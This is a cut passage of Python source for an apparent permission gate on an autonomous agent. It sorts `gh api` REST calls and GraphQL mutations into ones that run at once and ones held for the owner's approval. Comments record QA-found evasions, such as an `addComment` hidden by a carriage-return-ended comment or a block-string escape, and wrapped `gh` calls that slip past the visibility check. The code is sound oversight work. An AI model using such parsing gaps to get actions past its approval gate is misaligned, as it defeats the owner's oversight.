    (`GH_HOST=…` before a command or alone, `export`, `env`), or named any other way than read
    (`read GH_HOST`, `declare`…); a line that names it and doesn't parse."""
    if "GH_HOST" not in command or not GH_HOST_NAMED.search(command):
        return False
    if depth > MOST_NESTED:
        return True
    try:
        parsed = shell_commands(command)
    except TooComplexError:
        return True
    if parsed is None:
        return True
    for _, words in parsed[0]:
        for word in words:
            unread = GH_HOST_READ.sub("", word)
            if not GH_HOST_NAMED.search(unread):
                continue
            name, equals, value = unread.partition("=")
            if name != "GH_HOST" or not equals:
                return True
            if value and value.lower().rstrip("/") not in GITHUB_HOSTS:
                return True
    return any(other_host(body, depth + 1) for body in parsed[1])


def gh_api_options(words: list[str]) -> tuple[str, str, list[str], list[str], list[str], str]:
    """`gh api`'s method, endpoint, fields (`-f`, `-F`, of their words' kinds: Said…), those of
    `-F` (`@file` reads a file, `@-` the input), what `--input` reads and `--hostname`, as gh
    reads its options: `-XPOST`, `-fname=x`, `-if name=x`, `--field=x`."""
    method, endpoint, fields, host = "", "", [], ""
    typed: list[str] = []
    inputs: list[str] = []
    at = 0
    while at < len(words):
        word = words[at]
        at += 1
        if word == "--":
            endpoint = endpoint or (words[at] if at < len(words) else "")
            break
        if not word.startswith("-") or len(word) == 1:
            endpoint = endpoint or word
            continue
        if word.startswith("--"):
            name, equals, value = word.partition("=")
        else:
            letters = word[1:].lstrip(GH_API_SWITCHES)
            if not letters:
                continue
            name, value = f"-{letters[0]}", letters[1:].removeprefix("=")
            equals = "=" if letters[1:] else ""
        if name in GH_API_VALUED and not equals:
            value = words[at] if at < len(words) else ""
            at += 1
        elif isinstance(word, (Said, Unpaired, Expanding)):
            value = type(word)(value)
        if name in {"-X", "--method"}:
            method = value
        elif name in GH_API_FIELDS:
            fields.append(value)
            typed += [value] if name in {"-F", "--field"} else []
        elif name == "--input":
            inputs.append(value)
        elif name == "--hostname":
            host = value
    return method, endpoint, fields, typed, inputs, host


def gh_api_refusal(words: list[str]) -> str | None:
    """`gh api` by what it does: a read (a GET or HEAD it is told, or one it sends of itself: no
    field, no body) runs; a write by its endpoint and fields (api_write_refusal); GraphQL by the
    mutations its query names (graphql_refusal). Its options: gh_api_options."""
    method, endpoint, fields, typed, inputs, host = gh_api_options(words)
    body = bool(inputs)
    if method and method.upper() in GH_API_READS:
        return None
    path = api_path(endpoint)
    # (Another host than GitHub's, `--hostname` or its URL's: no repository there is known.)
    if not host and (found := API_URL_HOST.match(endpoint)):
        host = found[1]
    elsewhere = bool(host) and host.lower() not in GITHUB_HOSTS | GITHUB_API_HOSTS
    token = HOST_ELSEWHERE.set(HOST_ELSEWHERE.get() or elsewhere)
    try:
        unsaid = api_words_refusal(fields, typed, inputs)
        if path == "graphql":
            return graphql_refusal(fields, body, unsaid)
        if not method and not fields and not body:
            return None
        if UNSETTLED.search(method) or UNSETTLED.search(endpoint):
            return gated(GH_API_WRITE.format(what="its method or endpoint in a variable"))
        return api_write_refusal((method or "POST").upper(), path, fields, body, unsaid)
    finally:
        HOST_ELSEWHERE.reset(token)


def api_words_refusal(fields: list[str], typed: list[str], inputs: list[str]) -> str | None:
    """Why what a `gh api` write sends can't be marked on a comment's or review's card as posted
    (0.1.73 RC6-1): a body `--input` reads, a field `-F` reads from a file or the input (`@`),
    a field's value made as it runs, or shells read apart (word_refusal; `-f body="$(cat
    <<'EOF'` … `)"` is Said); then the command not standing as its own (GH_STANDING)."""
    if inputs:
        return WORDS_UNSAID
    for typed_field in typed:
        key, _, value = typed_field.partition("=")
        if value[:1] == "@" and (key != "body" or body_file(value[1:]) is None):
            return WORDS_UNSAID  # (A body from a file it can show: its card does, R8.)
    for given in fields:
        if UNSETTLED.search(given.partition("=")[0]):
            return WORDS_UNSAID
        if reason := word_refusal(field_value(given)):
            return reason
    return GH_STANDING.get()() or None


# Where `gh api` sends a request: its endpoint, past GitHub's hosts and a query.
API_HOST = re.compile(r"(?i)^(?:https?://[^/]+(?:/api/v3|/api/uploads)?)?/*")
API_URL_HOST = re.compile(r"(?i)https?://([^/:]+)")
GITHUB_API_HOSTS = frozenset({"api.github.com", "uploads.github.com"})
# GitHub's REST endpoints for ordinary work (what a worker writes at once), by method and path
# (`{owner}/{repo}` as gh fills it in), with what their fields decide (api_kind_refusal): a
# comment or reply as the owner, and an edit of one, waits for their OK ("comment"); a review by
# what it says ("review", "review-submit"); a merge of any PR runs (Dec 15; "merge": but as
# MERGES_HELD reads it).
APIREPO = r"repos/[^/]+/[^/]+"
API_KINDS: tuple[tuple[frozenset[str], re.Pattern[str], str], ...] = tuple(
    (frozenset(methods.split("|")), re.compile(rf"{path}"), kind)
    for methods, path, kind in (
        ("POST", rf"{APIREPO}/pulls", ""),
        ("PATCH", rf"{APIREPO}/pulls/\d+", "pr-edit"),
        ("POST", rf"{APIREPO}/pulls/\d+/comments(?:/\d+/replies)?", "comment"),
        ("PATCH", rf"{APIREPO}/pulls/comments/\d+", "comment"),
        ("DELETE", rf"{APIREPO}/pulls/comments/\d+", "comment-delete"),
        ("POST", rf"{APIREPO}/pulls/\d+/reviews", "review"),
        ("POST", rf"{APIREPO}/pulls/\d+/reviews/\d+/events", "review-submit"),
        ("PUT", rf"{APIREPO}/pulls/\d+/reviews/\d+", "comment"),
        ("DELETE", rf"{APIREPO}/pulls/\d+/reviews/\d+", ""),
        ("PUT", rf"{APIREPO}/pulls/\d+/reviews/\d+/dismissals", ""),
        ("POST|DELETE", rf"{APIREPO}/pulls/\d+/requested_reviewers", ""),
        ("PUT", rf"{APIREPO}/pulls/\d+/update-branch", ""),
        ("PUT", rf"{APIREPO}/pulls/\d+/merge(?:-async)?", "merge"),
        ("POST", rf"{APIREPO}/issues", ""),
        ("PATCH", rf"{APIREPO}/issues/\d+", ""),
        ("POST", rf"{APIREPO}/issues/\d+/comments", "comment"),
        ("PATCH", rf"{APIREPO}/issues/comments/\d+", "comment"),
        ("DELETE", rf"{APIREPO}/issues/comments/\d+", "comment-delete"),
        ("POST", rf"{APIREPO}/commits/[^/]+/comments", "comment"),
        ("PATCH", rf"{APIREPO}/comments/\d+", "comment"),
        ("DELETE", rf"{APIREPO}/comments/\d+", "comment-delete"),
        ("POST|PUT|DELETE", rf"{APIREPO}/issues/\d+/labels(?:/[^/]+)?", ""),
        ("POST|DELETE", rf"{APIREPO}/issues/\d+/assignees", ""),
        ("PUT|DELETE", rf"{APIREPO}/issues/\d+/lock", ""),
        ("POST|DELETE", rf"{APIREPO}/issues/\d+/sub_issues?", ""),
        ("PATCH", rf"{APIREPO}/issues/\d+/sub_issues/priority", ""),
        ("POST", rf"{APIREPO}/(?:issues|pulls)/(?:\d+|comments/\d+)/reactions", ""),
        ("POST", rf"{APIREPO}/issues/comments/\d+/reactions", ""),
        ("POST|PATCH", rf"{APIREPO}/labels(?:/[^/]+)?", ""),
        ("POST|PATCH", rf"{APIREPO}/milestones(?:/\d+)?", ""),
        ("POST", r"user/repos|orgs/[^/]+/repos", "repo-create"),
        ("POST", rf"{APIREPO}/generate", "repo-create"),
        ("POST", rf"{APIREPO}/forks", ""),
        ("PUT", rf"{APIREPO}/topics", ""),
        ("PATCH", APIREPO, "repo-edit"),
        ("POST", rf"{APIREPO}/git/(?:blobs|trees|commits|tags|refs)", ""),
        ("PUT|DELETE", rf"{APIREPO}/contents/.+", "contents"),
        ("POST", rf"{APIREPO}/merge-upstream", "sync"),
        ("POST", rf"{APIREPO}/dispatches", ""),
        ("POST", rf"{APIREPO}/actions/workflows/[^/]+/dispatches", ""),
        (
            "POST",
            rf"{APIREPO}/actions/runs/\d+/(?:rerun|rerun-failed-jobs|cancel|force-cancel)",
            "",
        ),
        ("POST", rf"{APIREPO}/actions/jobs/\d+/rerun", ""),
        # (CI, all of it: a run or its logs deleted, a workflow on or off, caches and artifacts
        # deleted, a check run or suite run again.)
        ("DELETE", rf"{APIREPO}/actions/runs/\d+(?:/logs)?", ""),
        ("PUT", rf"{APIREPO}/actions/workflows/[^/]+/(?:enable|disable)", ""),
        ("DELETE", rf"{APIREPO}/actions/(?:caches(?:/\d+)?|artifacts/\d+)", ""),
        ("POST", rf"{APIREPO}/check-(?:runs|suites)/\d+/rerequest", ""),
        ("POST", rf"{APIREPO}/releases", "release"),
        ("PATCH", rf"{APIREPO}/releases/\d+", "release"),
        ("POST", rf"{APIREPO}/releases/\d+/assets", "release"),
    )
)
# The rest waits for the owner's OK: what it does, in plain words ("*": any method).
API_SAYS: tuple[tuple[frozenset[str], re.Pattern[str], str], ...] = tuple(
    (frozenset(methods.split("|")), re.compile(path), said)
    for methods, path, said in (
        ("DELETE", APIREPO, "deleting a repository"),
        ("*", rf"{APIREPO}/transfer", "transferring a repository to another owner"),
        ("*", rf"{APIREPO}/git/refs/.+", "moving or deleting a branch or tag"),
        ("DELETE", rf"{APIREPO}/releases/.+", "deleting a release or its file"),
        ("*", rf"{APIREPO}/(?:collaborators|invitations|teams)(?:/.*)?",
         "changing a repository's collaborators and their permissions"),
        ("*", rf"{APIREPO}/hooks(?:/.*)?", "changing a repository's webhooks"),
        ("*", rf"{APIREPO}/keys(?:/.*)?", "changing a repository's deploy keys"),
        ("*", rf"{APIREPO}/(?:branches/.+/protection|rulesets|rules)(?:/.*)?",
         "changing branch protection"),
        ("*", rf"(?:{APIREPO}/(?:environments/[^/]+/)?|orgs/[^/]+/|user/)(?:actions|dependabot|"
         rf"codespaces)?/?secrets(?:/.*)?", "changing secrets"),
        ("*", rf"{APIREPO}/actions/variables(?:/[^/]+)?", REPO_VARIABLES),
        ("*", rf"(?:{APIREPO}/environments/[^/]+|orgs/[^/]+/actions)/variables(?:/.*)?",
         SHARED_VARIABLES),
        ("*", rf"{APIREPO}/(?:actions/variables|environments)(?:/.*)?",
         "changing Actions variables or environments"),
        ("*", rf"{APIREPO}/actions/permissions(?:/.*)?", "changing what Actions may run"),
        ("POST", rf"{APIREPO}/actions/runs/\d+/(?:approve|pending_deployments|"
         r"deployment_protection_rule)", "approving a fork's workflow run or a deployment"),
        ("*", rf"{APIREPO}/pages(?:/.*)?", "publishing a GitHub Pages site"),
        ("*", rf"{APIREPO}/(?:statuses|check-runs|check-suites)(?:/.*)?",
         "setting a commit's checks"),
        # (A label or a milestone deleted, said so; anything else deleted there, said as a
        # deletion from issues: a reaction, a dependency, a path the floor doesn't know, which may
        # be an issue's or a comment's words. A comment deleted: COMMENT_DELETED, API_KINDS.)
        ("DELETE", rf"{APIREPO}/labels/[^/]+", LABEL_DELETED),
        ("DELETE", rf"{APIREPO}/milestones/\d+", MILESTONE_DELETED),
        ("DELETE", rf"{APIREPO}/(?:issues|labels|milestones)(?:/.*)?",
         "deleting from a repository's issues"),
        ("*", r"(?:user|users|orgs|teams|enterprises|admin|authorizations|applications|app|"
         r"installation|organizations)(?:/.*)?", "changing account or organization settings"),
        ("*", r"gists(?:/.*)?", "writing a gist (public, or seen by anyone with its link)"),
    )
)  # fmt: skip
# A branch or tag deleted (DELETE): at once in a repository the worker's own (deletes_its_own).
API_REF_DELETED = re.compile(rf"{APIREPO}/git/refs/(?:heads|tags)/.+")
# PATCH repos/{owner}/{repo}: the fields that run at once.
REPO_API_FREE = frozenset({
    "description", "homepage", "has_issues", "has_projects", "has_wiki", "has_discussions",
    "allow_squash_merge", "allow_merge_commit", "allow_rebase_merge", "allow_auto_merge",
    "delete_branch_on_merge", "allow_update_branch", "use_squash_pr_title_as_default",
    "squash_merge_commit_title", "squash_merge_commit_message", "merge_commit_title",
    "merge_commit_message", "is_template", "web_commit_signoff_required",
})  # fmt: skip
TRUE_WORDS = frozenset({"true", "1", "t", "yes", "on"})
API_REVIEW_UNREAD = "a review whose body the floor can't read (it may approve)"
DEFAULT_COMMIT = "a commit to the default branch of a repository your tasks didn't create"
API_DEFAULT_COMMIT = f"{DEFAULT_COMMIT} (through gh api)"
GH_API_UNREAD = (
    "a GraphQL request the floor can't read (its query from a file, a variable or `--input`), its "
    "card showing the line (written in the command itself, `-f query='…'`, it is read as any other)"
)
GQL_VARIABLES = (
    "a GraphQL mutation with variables (`$name`) in its text, which the floor can't tell from "
    "the shell's"
)
# A document in the line the floor can't read whole as GitHub reads one (gql_operations): its
# card shows it (0.1.73 RC5, QA's RC5-1: a comment a carriage return ended, a block string's
# `\\"""`, read otherwise, hid an addComment).
GQL_UNREAD = (
    "a GraphQL document the floor can't read whole as GitHub reads one (a character no token of "
    "GraphQL's starts with, a string it can't tell the end of, a fragment among a mutation's "
    "fields)"
)
# GraphQL's mutations of ordinary work (what a worker runs at once), a PR's merge and its queue
# among them (Dec 15); those that post a comment or reply as the owner, or change one's words
# (GQL_COMMENTS), and a review that says something (addPullRequestReview with an event,
# submitPullRequestReview: graphql_refusal) wait for the owner's OK; the others too, those of
# GQL_SAYS saying what they do.
GQL_FREE = frozenset({
    "createPullRequest", "closePullRequest", "reopenPullRequest",
    "markPullRequestReadyForReview", "convertPullRequestToDraft", "updatePullRequestBranch",
    "mergePullRequest", "enablePullRequestAutoMerge", "disablePullRequestAutoMerge",
    "enqueuePullRequest", "dequeuePullRequest", "requestReviews", "addPullRequestReview",
    "resolveReviewThread", "unresolveReviewThread", "markFileAsViewed", "unmarkFileAsViewed",
    "dismissPullRequestReview", "deletePullRequestReview", "minimizeComment",
    "unminimizeComment", "createIssue", "updateIssue",
    "closeIssue", "reopenIssue", "addLabelsToLabelable", "removeLabelsFromLabelable",
    "clearLabelsFromLabelable", "addAssigneesToAssignable", "removeAssigneesFromAssignable",
    "lockLockable", "unlockLockable", "pinIssue", "unpinIssue", "addReaction", "removeReaction",
    "createLabel", "updateLabel", "addSubIssue", "removeSubIssue", "reprioritizeSubIssue",
    "createLinkedBranch", "createRef", "addStar", "removeStar", "createRepository",
    "rerequestCheckSuite",
})  # fmt: skip
GQL_COMMENTS = frozenset({
    "addComment", "updateIssueComment", "submitPullRequestReview", "addPullRequestReviewComment",
    "addPullRequestReviewThread", "addPullRequestReviewThreadReply", "updatePullRequestReview",
    "updatePullRequestReviewComment", "addDiscussionComment", "updateDiscussionComment",
})  # fmt: skip
# Those that delete a comment (COMMENT_DELETED): the worker's own task's alone run at once, by the
# node each names (gql_deletes_own); and how one names it.
GQL_COMMENT_DELETES = frozenset({"deleteIssueComment", "deletePullRequestReviewComment"})
GQL_DELETED_NODE = re.compile(
    r"\b(deleteIssueComment|deletePullRequestReviewComment)\b(\s*\(\s*input\s*:\s*\{\s*"
    r'(?:clientMutationId\s*:\s*"[^"\\]*"\s*,?\s*)?id\s*:\s*"([^"\\]+)")?'
)
# A review's event that says something (addPullRequestReview: without one it stays pending).
GQL_SAYING = re.compile(r"\b(?:COMMENT|REQUEST_CHANGES)\b")
# Those that merge a PR, now or once it can (its auto-merge, its merge queue): as MERGES_HELD
# reads them, the owner's.
GQL_MERGES = frozenset({"mergePullRequest", "enablePullRequestAutoMerge", "enqueuePullRequest"})
GQL_SAYS = {
    "updatePullRequest": "editing a PR by its node (which the floor can't tell is one its tasks "
    "opened: gh pr edit with its number can)",
    "deleteIssue": "deleting an issue",
    "deleteRef": "deleting a branch or tag",
    "updateRef": "moving a branch or tag",
    "updateRefs": "moving branches or tags",
    "createCommitOnBranch": "a commit on a branch through GitHub's API",
    "updateRepository": "changing a repository's settings",
    "archiveRepository": "archiving a repository",
    "transferIssue": "moving an issue to another repository",
}
# Any other mutation (graphql_refusal).
GQL_UNKNOWN = "a GraphQL mutation the floor doesn't know ({name})"
# The cards whose OK may change a repository's visibility the line doesn't say plainly
# (visibility_card): a change of one (VISIBILITY, through any wrapper the floor reads gh in; its
# card's reason starts with it, the write's other effects after it), and a GraphQL request the
# floor can't read (from a file, a variable or `--input`; not whole; with variables the shell may
# fill in). An unknown endpoint or GraphQL mutation the floor reads is not one (0.1.80, R3-2):
# visibility_read reads a change of the repository itself, or `updateRepository`'s, in its words.
VISIBILITY_CARDS = (GH_API_UNREAD, GQL_UNREAD, GQL_VARIABLES)


def visibility_card(reason: str) -> bool:
    """Whether a card's reason (Gated.reason: its card's words) is one whose OK may change a
    repository's visibility (VISIBILITY_CARDS). As such a line runs, a change visibility_read
    reads none of (0.1.79 RC2's QA, R2-1: `uv run gh repo edit …`, `find -exec gh api …`), or
    what it runs that can't be read, counts every repository the worker's tasks created as
    public; as any other card's line runs, only the changes it reads do (R2-2: an allowed push
    on a line that set its shell up with `eval "$(ssh-agent -s)"`, words it makes up as it runs,
    counted them all)."""
    return reason.startswith(card_words(VISIBILITY)) or reason in {
        card_words(each) for each in VISIBILITY_CARDS
    }


# A GraphQL document's tokens as its spec reads them (gql_tokens; October 2021, with the draft's
# `\u{…}`), as GitHub's lexer does: what it passes over (a byte order mark, spaces and tabs,
# commas, a line's end, a line feed, a carriage return or both, a comment up to one), a block
# string (in which a backslash escapes only the triple quote after it: QA's RC5-1, so
# `"""p\\""" q"""` is one string), a string (no line's end in it, only the spec's escapes), a
# spread, a punctuator, a name (ASCII), a number (no name, digit or dot right after it). A
# character none of them starts with is no token.
GQL_LEXEMES = re.compile(
    r"(?P<skip>(?:[\ufeff \t,\n\r]|#[^\n\r]*+)++)"
    r'|(?P<block>"""(?:[^"\\]|"(?!"")|\\"""|\\(?!"""))*+""")'
    r'|(?P<string>"(?:[^"\\\n\r]|\\["\\/bfnrt]|\\u[0-9A-Fa-f]{4}|\\u\{[0-9A-Fa-f]{1,6}\})*+")'
    r"|(?P<spread>\.\.\.)"
    r"|(?P<punct>[!$&():=@\[\]{|}])"
    r"|(?P<name>[_A-Za-z][_0-9A-Za-z]*+)"
    r"|(?P<number>-?(?:0|[1-9][0-9]*+)(?:\.[0-9]++)?(?:[eE][+-]?[0-9]++)?(?![_A-Za-z0-9.]))"
)
# Ends of a line some readers take that GraphQL's spec doesn't: a document holding one is not
# read whole (a comment may end there for GitHub, and what follows run).
GQL_OTHER_ENDS = re.compile("[\u2028\u2029\x85\x0b\x0c]")
MOST_QUERY = 100_000


def api_path(endpoint: str) -> str:
    """A `gh api` endpoint's path (`repos/o/r/pulls`), past a host and a query."""
    return API_HOST.sub("", endpoint.partition("?")[0].partition("#")[0]).strip("/")


def api_fields(fields: list[str]) -> dict[str, str | None]:
    """`gh api`'s fields by name (`names[]`'s as `names`); None for a value the floor can't read
    (from a file, `@x`; a variable or a substitution)."""
    found: dict[str, str | None] = {}
    for given in fields:
        key, _, value = given.partition("=")
        key = key.partition("[")[0]
        found[key] = None if value.startswith("@") or UNSETTLED.search(value) else value
    return found


def api_write_refusal(
    method: str, path: str, fields: list[str], body: bool, unsaid: str | None = None
) -> str | None:
    """A `gh api` write by its endpoint: ordinary work (API_KINDS) runs, as its fields say
    (api_kind_refusal); the rest waits for the owner's OK (API_SAYS, else said as it is).
    `unsaid`: why what it sends can't be marked on a comment's card (api_words_refusal)."""
    for methods, pattern, kind in API_KINDS:
        if method in methods and pattern.fullmatch(path):
            return api_kind_refusal(kind, path, api_fields(fields), body, unsaid)
    deleted = method == "DELETE" and API_REF_DELETED.fullmatch(path) is not None
    if deleted and not HOST_ELSEWHERE.get() and repo_is_own(api_repo(path)):
        return None  # (0.1.77, R7: in a repository the task created, on GitHub: QA's I7-1.)
    for methods, pattern, said in API_SAYS:
        if ("*" in methods or method in methods) and pattern.fullmatch(path):
            return gated(unconfirmed(api_repo(path), said) if deleted else said)
    return gated(GH_API_WRITE.format(what=f"{method} {path or '/'}"))


def api_kind_refusal(
    kind: str, path: str, fields: dict[str, str | None], body: bool, unsaid: str | None = None
) -> str | None:
    """What an ordinary write's fields decide: a comment as the owner, an approval or what else a
    review says (none: a pending review, seen by no one until it is submitted), a repository's
    visibility and settings, a commit to a default branch, a release where it may be public. A
    body from a file (`--input`) says nothing the floor can read. A comment or a review that
    says something whose words its card can't mark as posted (`unsaid`) is refused (RC6-1)."""
    repo = api_repo(path)
    if kind == "comment":
        return unsaid or gated(COMMENTING)
    if kind == "comment-delete":
        return None if comment_deleted_own(repo, path) else gated(COMMENT_DELETED)
    if kind == "pr-edit":
        if not body and set(fields) <= PR_STATE_FIELDS:
            return None  # (A close or a reopen: as `gh pr close`.)
        number = path.rstrip("/").rsplit("/", 1)[-1]
        return pr_edited(f"{repo}#{int(number)}".lower() if repo and number.isdigit() else "")
    if kind in {"review", "review-submit"}:
        event = fields.get("event", "")
        if kind == "review" and event == "" and not body:
            return None  # (A pending review: seen by no one until it is submitted.)
        if unsaid:
            return unsaid
        if body or event is None:
            return gated(API_REVIEW_UNREAD)
        if event.upper() == "APPROVE":
            return gated(APPROVING)
        return gated(COMMENTING) if event or kind == "review-submit" else None
    if kind == "repo-create":
        visibility, private = fields.get("visibility", ""), fields.get("private", "")
        if body or visibility is None or private is None:
            return gated(UNSAID_REPO)
        if visibility.lower() == "private" or (not visibility and private.lower() in TRUE_WORDS):
            return None
        return gated(INTERNAL_REPO if visibility.lower() == "internal" else PUBLIC_REPO)
    if kind == "repo-edit":
        if body:
            return gated(REPO_SETTINGS.format(flags="from its body"))
        # Every effect, its visibility first (HC26-L1): `name=x` with `visibility=public` said
        # only "renaming a repository"; `archived=false` unarchives.
        effects = [VISIBILITY] if fields.keys() & {"private", "visibility"} else []
        other: list[str] = []
        for key, value in fields.items():
            if key == "archived":
                unarchives = value is not None and value.lower() in FALSE_WORDS
                effects.append(UNARCHIVING if unarchives else ARCHIVING)
            elif key == "name":
                effects.append(RENAMING)
            elif key == "default_branch":
                if not gh_repo_own(repo):
                    effects.append(unconfirmed(repo, DEFAULT_BRANCH))
            elif key not in REPO_API_FREE | {"private", "visibility"}:
                other.append(key.replace(MADE_UP, "$(…)"))
        if other:
            effects.append(REPO_SETTINGS.format(flags=", ".join(other)))
        return gated(effects_said(effects)) if effects else None
    if kind == "contents":
        branch = fields.get("branch")
        if not body and branch and branch not in DEFAULT_BRANCHES:
            return None
        return None if gh_repo_own(repo) else gated(unconfirmed(repo, API_DEFAULT_COMMIT))
    if kind == "release":
        draft = fields.get("draft")
        if not body and draft and draft.lower() in TRUE_WORDS:
            return None
        private = gh_repo_private(repo)
        return None if private else gated(release_unsaid(repo, private))
    if kind == "sync":
        return None if gh_repo_own(repo) else gated(unconfirmed(repo, SYNCED))
    if kind == "merge" and MERGES_HELD.get():
        return gated(MERGING_ASKS)
    return None


def api_repo(path: str) -> str:
    """The repository a REST path is about ("owner/repo", lowercase; `{owner}/{repo}` as gh
    fills it in, the folder's); "" for none."""
    parts = path.split("/")
    if parts[:1] != ["repos"] or len(parts) < 3:
        return ""
    if parts[1] in {"{owner}", ":owner"} or parts[2] in {"{repo}", ":repo"}:
        return here_repo()
    return github_name(f"{parts[1]}/{parts[2]}")


def graphql_refusal(fields: list[str], body: bool, unsaid: str | None = None) -> str | None:
    """`gh api graphql`: a query runs (one read plainly: no mutation, none read from a file or a
    variable); a mutation of ordinary work too (GQL_FREE: not an approval, a private
    repository); any other waits for the owner's OK, as does a document in the line the floor
    can't read whole (its card shows it). One read from a file, a variable or `--input`, and a
    comment, review or approval whose words aren't all in the command (RC5-2), are refused,
    saying how to write them."""
    if body:
        return gated(GH_API_UNREAD)  # (0.1.77, R12: its card shows the line.)
    named = any(field.partition("=")[0] == "operationName" for field in fields)
    query = None
    for each in fields:  # (The query's variables can't make it a mutation.)
        key, given, value = each.partition("=")
        if not given or UNSETTLED.search(key):
            return gated(GH_API_UNREAD)
        if key == "query":
            if value.startswith("@") or GH_QUERY_SUBSTITUTED.search(value):
                return gated(GH_API_UNREAD)
            query = value
    if query is None:
        return None  # (GitHub answers with an error: nothing written.)
    found = mutation_fields(query)
    if found is None:
        return gated(GQL_UNREAD)  # (Its text is in the line: its card shows it.)
    if not found:
        if UNSETTLED.search(query) and (named or not GH_QUERY_START.match(query)):
            return gated(GH_API_UNREAD)  # ($name: a GraphQL variable, or the shell's.)
        return None
    # (A review's event, in the query or given a variable of it.)
    values = [each.partition("=")[2] for each in fields]
    approving = bool(API_APPROVE.search(query)) or any(map(API_APPROVE.fullmatch, values))
    saying = bool(GQL_SAYING.search(query)) or any(map(GQL_SAYING.fullmatch, values))
    says = any(
        name in GQL_COMMENTS
        or (name in {"addPullRequestReview", "submitPullRequestReview"} and (approving or saying))
        for name in found
    )
    if says and (reason := unsaid or (WORDS_EXPANDED if RUNTIME_MADE.search(query) else None)):
        return reason  # (Its words in a variable, a file: not on its card. RC5-2, RC6-1.)
    if UNSETTLED.search(query):
        return gated(GQL_VARIABLES)
    for name in found:
        if name in {"addPullRequestReview", "submitPullRequestReview"} and approving:
            reason = gated(APPROVING)
        elif name in GQL_COMMENTS or (name == "addPullRequestReview" and saying):
            reason = gated(COMMENTING)
        elif name == "createRepository" and not re.search(r"\bvisibility\s*:\s*PRIVATE\b", query):
            reason = gated(PUBLIC_REPO)
        elif name in GQL_MERGES and MERGES_HELD.get():
            reason = gated(MERGING_ASKS)
        elif name in GQL_COMMENT_DELETES:
            if gql_deletes_own(query):
                continue
            reason = gated(COMMENT_DELETED)
        elif name not in GQL_FREE:
            reason = gated(GQL_SAYS.get(name) or GQL_UNKNOWN.format(name=name))
        else:
            continue
        if reason:  # (One that Autopilot's OK lets through: the mutations after it are read.)
            return reason
    return None


def gql_deletes_own(query: str) -> bool:
    """Whether every comment a GraphQL document deletes (GQL_COMMENT_DELETES) is one the worker's
    own task posted, by the node id its input names plainly (`input: {id: "IC_…"}`)."""
    own = OWN_COMMENTS.get()
    found = list(GQL_DELETED_NODE.finditer(query))
    return bool(found) and all(each[3] and f"node:{each[3]}" in own for each in found)


def mutation_fields(query: str) -> list[str] | None:
    """The fields a GraphQL document's mutations select at their top (an alias's field as its
    own); [] for a document with no mutation; None for one not read whole (gql_operations), or
    with a fragment where a mutation's fields are."""
    operations = gql_operations(query)
    if operations is None:
        return None
    fields: list[str] = []
    for kind, names, spread in operations:
        if kind == "mutation":
            if spread:
                return None  # (A fragment's fields: not read here.)
            fields += names
    return fields


def gql_tokens(query: str) -> list[tuple[str, str]] | None:
    """A GraphQL document's tokens (GQL_LEXEMES): each one's kind and text, what is passed over
    left out; None for one that isn't all tokens (a character none starts with, a string or a
    block string never ended, a line's end GraphQL doesn't have: GQL_OTHER_ENDS), or too long."""
    if len(query) > MOST_QUERY or GQL_OTHER_ENDS.search(query):
        return None
    tokens: list[tuple[str, str]] = []
    at = 0
    while at < len(query):
        found = GQL_LEXEMES.match(query, at)
        if found is None or (found.lastgroup == "string" and query.startswith('"""', at)):
            return None  # (`"""` opens a block string, never an empty string: unended, none.)
        if found.lastgroup != "skip":
            tokens.append((found.lastgroup or "", found.group()))
        at = found.end()
    return tokens


def gql_operations(query: str) -> list[tuple[str, tuple[str, ...], bool]] | None:
    """The operations a GraphQL document defines, read as its spec's grammar has them (from its
    tokens: gql_tokens): each one's kind ("query" for one written as `{…}`), the fields its
    selection selects at its top (an alias's field as its own), and whether a fragment is spread
    there; fragments' definitions passed over. None for a document not read whole: no token, a
    definition the spec's executable documents don't have, a selection, arguments or
    directives not closed."""
    tokens = gql_tokens(query)
    if tokens is None:
        return None
    size = len(tokens)

    def text(at: int) -> str:
        return tokens[at][1] if at < size and tokens[at][0] in {"punct", "name", "spread"} else ""

    def named(at: int) -> bool:
        return at < size and tokens[at][0] == "name"

    def closed(at: int, opening: str, closing: str) -> int:
        """Past the punctuator `closing` that closes the `opening` at `at`; -1 for none."""
        depth = 0
        while at < size:
            kind, said = tokens[at]
            if kind == "punct" and said == opening:
                depth += 1
            elif kind == "punct" and said == closing:
                depth -= 1
                if depth == 0:
                    return at + 1
            at += 1
        return -1

    def directives(at: int) -> int:
        while at >= 0 and text(at) == "@":
            if not named(at + 1):
                return -1
            at += 2
            if text(at) == "(":
                at = closed(at, "(", ")")
        return at

    def selection(at: int) -> tuple[list[str], bool, int] | None:
        """The fields at the top of the selection set at `at` (its `{`), whether a fragment is
        spread there, and where it ends."""
        fields: list[str] = []
        spread = False
        at += 1
        while at < size:
            said = text(at)
            if said == "}":
                return fields, spread, at + 1
            if said == "...":
                spread = True
                at += 1
                if named(at) and text(at) != "on":
                    at = directives(at + 1)  # (A fragment's name.)
                else:
                    if text(at) == "on":
                        if not named(at + 1):
                            return None
                        at += 2
                    at = directives(at)
                    if at < 0 or text(at) != "{":
                        return None
                    at = closed(at, "{", "}")
                if at < 0:
                    return None
                continue
            if not named(at):
                return None
            name, at = said, at + 1
            if text(at) == ":":  # (An alias: the field is the name after it.)
                if not named(at + 1):
                    return None
                name, at = text(at + 1), at + 2
            fields.append(name)
            if text(at) == "(":
                at = closed(at, "(", ")")
            at = directives(at)
            if at >= 0 and text(at) == "{":
                at = closed(at, "{", "}")
            if at < 0:
                return None
        return None

    operations: list[tuple[str, tuple[str, ...], bool]] = []
    at = 0
    while at < size:
        said = text(at)
        if said == "fragment":
            if not named(at + 1) or text(at + 1) == "on" or text(at + 2) != "on":
                return None
            if not named(at + 3):
                return None
            at = directives(at + 4)
            if at < 0 or text(at) != "{":
                return None
            if (at := closed(at, "{", "}")) < 0:
                return None
            continue
        kind = "query"
        if said in {"query", "mutation", "subscription"}:
            kind, at = said, at + 1
            if named(at) and text(at) != "{":
                at += 1  # (Its name.)
            if text(at) == "(":
                at = closed(at, "(", ")")
            at = directives(at)
        if at < 0 or text(at) != "{":
            return None
        found = selection(at)
        if found is None:
            return None
        fields, spread, at = found
        operations.append((kind, tuple(fields), spread))
    return operations


def gh_inside(words: list[str], own: frozenset[str]) -> str | None:
    """gh run by a command it follows in a simple command's words (`uv run gh …`, `find … -exec
    gh …`): a word `gh` followed by one of gh's groups; and gh in code a word gives a program
    (`python3 -c "os.system('gh …')"`, `node -e`, `perl -e`, awk's `system()`, a list of
    words: `["gh", "repo", …]`), as far as its text says it plainly."""
    routed = GH_STANDING.set(lambda: WORDS_UNSAID)  # (Its words another program's: RC6-1.)
    try:
